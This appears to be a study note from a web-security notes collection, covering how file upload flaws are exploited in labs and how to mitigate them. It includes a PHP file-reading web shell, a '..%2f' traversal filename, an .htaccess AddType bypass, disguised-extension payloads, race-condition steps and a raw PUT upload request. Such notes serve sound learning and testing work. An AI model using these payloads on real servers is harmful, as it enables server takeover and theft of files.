[Home](../README.md) / [Nothing Much](README.md)

# File upload vulnerabilities

> **In plain words:** A harmful file is accepted as if it were a normal one.

**On this page:** [What it is](#what-it-is) · [Impact](#impact) · [How uploads are sent](#how-uploads-are-sent) · [Lab techniques](#lab-techniques) · [Other risks](#other-risks) · [Mitigation](#mitigation)

## What it is

A site lets users upload files without checking them properly.

## Impact

It depends on what the site fails to check (size, type, name or content) and what it does with the file afterwards.

- **Web shell:** a server-side script gives the attacker control of the server.
- **Overwritten files:** a file with the same name replaces an important one.
- **Wrong location:** with directory traversal, the file lands in another folder.
- **Denial of service:** very large files fill the disk.

## How uploads are sent

| Content type | Used for |
|---|---|
| `application/x-www-form-urlencoded` | Short text, such as a name or address |
| `multipart/form-data` | Files, such as images and PDFs |

## Lab techniques

### 1. No restrictions

Upload a PHP file that reads a secret, then open it:

```php
<?php echo file_get_contents('/path/to/target/file'); ?>
```

### 2. Content-Type check

Intercept the upload and change the type to `image/jpeg`.

### 3. Path traversal

The upload folder does not run scripts, so place the file one level higher:

1. Change the file name:

```http
Content-Disposition: form-data; name="avatar"; filename="..%2fexploit.php"
```

2. Open `/files/avatars/..%2fexploit.php`, which is the same as `/files/exploit.php`.

### 4. Blocked extensions

Upload two files. The first tells Apache to run a new extension as PHP.

1. Upload a file named `.htaccess` with content type `text/plain` and this content:

```apache
AddType application/x-httpd-php .l33t
```

2. Upload the PHP file again as `exploit.l33t`.
3. Open `exploit.l33t`. The server runs it.

### 5. Disguised extensions

```text
exploit.php.jpg
exploit.php.
exploit%2Ephp
exploit.asp;.jpg
exploit.asp%00.jpg
exploit.p.phphp
```

### 6. Polyglot file

*Not done yet.* A polyglot is a file that is valid as two types, such as an image that also contains PHP.

### 7. Race condition

The file exists for a moment before it is checked and removed.

1. Prepare the upload request and a `GET` request for the file.
2. Send them together, using a parallel group in Repeater or Turbo Intruder.

For uploads from a URL, the file may go to a randomly named temporary folder. If the name comes from a weak function such as PHP's `uniqid()`, it may be guessed. A larger file, with the payload first and padding after it, gives more time.

## Other risks

- **Stored XSS:** HTML and SVG files can contain scripts.
- **XXE:** Office and other XML-based files may be parsed on the server.
- **PUT requests:** some servers accept files this way even without an upload page:

```http
PUT /images/exploit.php HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-httpd-php
Content-Length: 49

<?php echo file_get_contents('/path/to/file'); ?>
```

See also the [file upload test cases](../black-box-testing/06-payloads-and-test-cases.md).

## Mitigation

- Allow only a fixed list of file extensions.
- Reject names that contain folder parts such as `../`.
- Rename uploaded files.
- Move files to permanent storage only after all checks pass.
- Use a proven framework for uploads.

---

Previous: [OWASP Top 10 at a glance](01-owasp-top-10.md) | Next: [SSRF labs](03-ssrf.md)
